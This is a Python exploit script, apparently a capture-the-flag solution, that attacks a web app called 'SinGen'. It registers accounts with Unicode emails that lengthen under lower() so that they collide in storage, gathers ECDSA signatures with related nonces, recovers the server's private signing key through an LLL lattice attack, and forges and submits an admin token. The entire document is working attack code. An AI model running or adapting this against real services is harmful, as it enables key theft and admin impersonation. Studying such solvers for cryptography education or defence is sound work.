#!/usr/bin/env python3
import base64
import hashlib
import json
import os
import random
import sys
import time

import requests
from ecdsa.curves import BRAINPOOLP512r1
from fpylll import IntegerMatrix, LLL


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:5000"

CURVE = BRAINPOOLP512r1
G = CURVE.generator
n = int(G.order())
ORDER_BYTES = (n.bit_length() + 7) // 8
B = 1 << 128

ADMIN_ACCOUNT = "whale@whale-tw.com"
TARGET_MESSAGE = "SinGen Said: At sunrise, when it answers over my signal, I sit by the sun."

N_SIGS = 16
PASSWORD = "A" * 16


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def canonical_payload(account: str, message: str) -> str:
    return json.dumps(
        {"account": account, "message": message},
        ensure_ascii=False,
        sort_keys=True,
        separators=(",", ":"),
    )


def message_hash(account: str, message: str) -> int:
    return int.from_bytes(hashlib.sha512(canonical_payload(account, message).encode()).digest(), "big")


def unpack_token(token: str):
    p0, p1, p2 = token.split(".")
    assert p0 == "singen"
    payload = json.loads(b64u_decode(p1).decode())
    sig = b64u_decode(p2)
    r = int.from_bytes(sig[:ORDER_BYTES], "big")
    s = int.from_bytes(sig[ORDER_BYTES:], "big")
    return payload["account"], payload["message"], r, s


def pack_token(account: str, message: str, r: int, s: int) -> str:
    payload = canonical_payload(account, message).encode()
    sig = r.to_bytes(ORDER_BYTES, "big") + s.to_bytes(ORDER_BYTES, "big")
    return f"singen.{b64u(payload)}.{b64u(sig)}"


def centered(x: int) -> int:
    x %= n
    return x if x <= n // 2 else x - n


def collect_signatures():
    sigs = []
    run = f"{int(time.time())}_{random.randrange(1 << 32):08x}"

    # Before lower(): 2 + 32767 + suffix < 0x9999
    # After lower(): "a@" + ("i\u0307" * 32767) has exactly 0x10000 chars.
    base_email = "a@" + "\u0130" * 32767

    for i in range(N_SIGS):
        email = base_email + f".{run}.{i}.com"

        sess = requests.Session()

        r = sess.post(
            BASE + "/register",
            data={"email": email, "password": PASSWORD},
            allow_redirects=False,
            timeout=30,
        )

        r = sess.post(
            BASE + "/login",
            data={"email": email, "password": PASSWORD},
            allow_redirects=False,
            timeout=30,
        )

        sel = {
            "time": i % 50,
            "motion": (7 * i) % 50,
            "place": (11 * i) % 50,
            "seat": (13 * i) % 50,
        }

        r = sess.post(BASE + "/api/generate", json=sel, timeout=30)
        data = r.json()
        if not data.get("ok"):
            raise RuntimeError(f"generate failed at {i}: {r.status_code} {data}")

        account, message, rr, ss = unpack_token(data["token"])
        sigs.append((account, message, rr, ss))
        print(f"[+] sig {i:02d}: msg={message[:70]!r}")

    stored_accounts = {x[0] for x in sigs}
    assert len(stored_accounts) == 1, "stored account collision failed"
    print(f"[+] same stored account length = {len(sigs[0][0])}")
    return sigs


def recover_private_key(sigs):
    acc0, msg0, r0, s0 = sigs[0]
    z0 = message_hash(acc0, msg0)

    A = []
    C = []

    # k_i = K + e_i, |e_i| < 2^128.
    # Eliminate common K against signature 0:
    # A_i * d + C_i = e_i - e_0 mod n, small RHS.
    for acc, msg, r, s in sigs[1:]:
        zi = message_hash(acc, msg)

        a = (s0 * r - s * r0) % n
        c = (s0 * zi - s * z0) % n
        den = (s0 * s) % n
        inv_den = pow(den, -1, n)

        A.append(int((a * inv_den) % n))
        C.append(int((c * inv_den) % n))

    T = [(-x) % n for x in C]
    m = len(A)

    # Embedding lattice for CVP:
    # find d such that d*A is close to T modulo n.
    W = n // B
    M = n

    rows = []
    for i in range(m):
        row = [0] * (m + 2)
        row[i] = n * W
        rows.append(row)

    rows.append([x * W for x in A] + [1, 0])
    rows.append([x * W for x in T] + [0, M])

    rows = [[int(x) for x in row] for row in rows]

    mat = IntegerMatrix(len(rows), len(rows[0]))
    for i in range(len(rows)):
        for j in range(len(rows[0])):
            mat[i, j] = int(rows[i][j])
    print(f"[+] LLL dimension: {mat.nrows} x {mat.ncols}")
    LLL.reduction(mat)

    candidates = set()
    for i in range(mat.nrows):
        row = list(mat[i])
        if abs(row[-1]) == M:
            if row[-1] == M:
                d = (-row[-2]) % n
            else:
                d = row[-2] % n
            candidates.add(d)

    print(f"[+] candidates: {len(candidates)}")

    for d in candidates:
        ks = []
        for acc, msg, r, s in sigs:
            z = message_hash(acc, msg)
            k = ((z + r * d) * pow(s, -1, n)) % n
            ks.append(k)

        diffs = [centered(k - ks[0]) for k in ks]
        if all(abs(x) < B for x in diffs):
            print("[+] recovered signing scalar")
            return d

    raise RuntimeError("private key recovery failed; try increasing N_SIGS")


def forge_admin_token(d: int) -> str:
    while True:
        k = random.randrange(1, n)
        R = k * G
        r = R.x() % n
        if r == 0:
            continue

        z = message_hash(ADMIN_ACCOUNT, TARGET_MESSAGE)
        s = (pow(k, -1, n) * (z + r * d)) % n
        if s:
            return pack_token(ADMIN_ACCOUNT, TARGET_MESSAGE, r, s)


def main():
    sigs = collect_signatures()
    d = recover_private_key(sigs)
    token = forge_admin_token(d)

    print("[+] forged admin token:")
    print(token)

    r = requests.post(BASE + "/api/verify", json={"token": token}, timeout=30)
    print("[+] verify response:")
    print(r.text)


if __name__ == "__main__":
    main()